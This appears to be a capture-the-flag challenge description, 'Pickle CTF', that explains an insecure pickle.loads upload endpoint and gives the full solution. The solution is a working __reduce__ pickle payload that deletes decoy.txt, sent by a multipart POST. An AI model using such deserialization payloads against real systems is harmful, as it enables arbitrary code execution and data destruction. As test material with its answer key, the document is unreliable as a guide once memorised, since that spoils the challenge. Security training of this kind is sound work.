# ACAP-053 — Pickle CTF

**Difficulty:** 3 — Professional
**Type:** offensive

## Scenario

A CTF-style challenge application called "Pickle CTF" presents the user with its own flag-reading source code and invites them to upload a pickle file. The app intentionally shows a `decoy.txt` instead of the real `flag.txt`, challenging the user to manipulate the server's filesystem state in order to make the application return the real flag.

## Vulnerability

The `POST /` endpoint accepts a multipart file upload and passes the raw bytes directly to `pickle.loads()` without any sanitisation or class restriction:

```python
if pickle_file:
    pickle.loads(await pickle_file.read())
```

Python's `pickle` module executes arbitrary code during deserialization via the `__reduce__` protocol. An attacker can craft a pickle payload that runs any OS command when loaded. The flag-reading logic prefers `decoy.txt` over `flag.txt`:

```python
if os.path.exists('decoy.txt'):
    flag = open('decoy.txt').read()
else:
    flag = open('flag.txt').read()
```

By uploading a pickle that deletes `decoy.txt`, the attacker causes the subsequent read (in the same request handler, after `pickle.loads` returns) to fall through to `flag.txt`.

## Attack Path

1. Craft a malicious Python pickle payload that executes `os.remove('decoy.txt')` on deserialization:
   ```python
   import pickle, os

   class Exploit(object):
       def __reduce__(self):
           return (os.remove, ('decoy.txt',))

   with open('evil.pkl', 'wb') as f:
       pickle.dump(Exploit(), f)
   ```
2. Upload `evil.pkl` via `POST /` using multipart form data with the field name `pickle_file`:
   ```
   POST /
   Content-Type: multipart/form-data; boundary=...

   --...
   Content-Disposition: form-data; name="pickle_file"; filename="evil.pkl"
   <binary pickle data>
   --...--
   ```
3. The server deserializes the payload (removing `decoy.txt`), then immediately reads `flag.txt` (since `decoy.txt` no longer exists) and renders it in the response.

## Flag Location

The flag is returned in the HTML response body of `POST /` inside the `<h5>` element: `The current flag is: <flag_value>`.
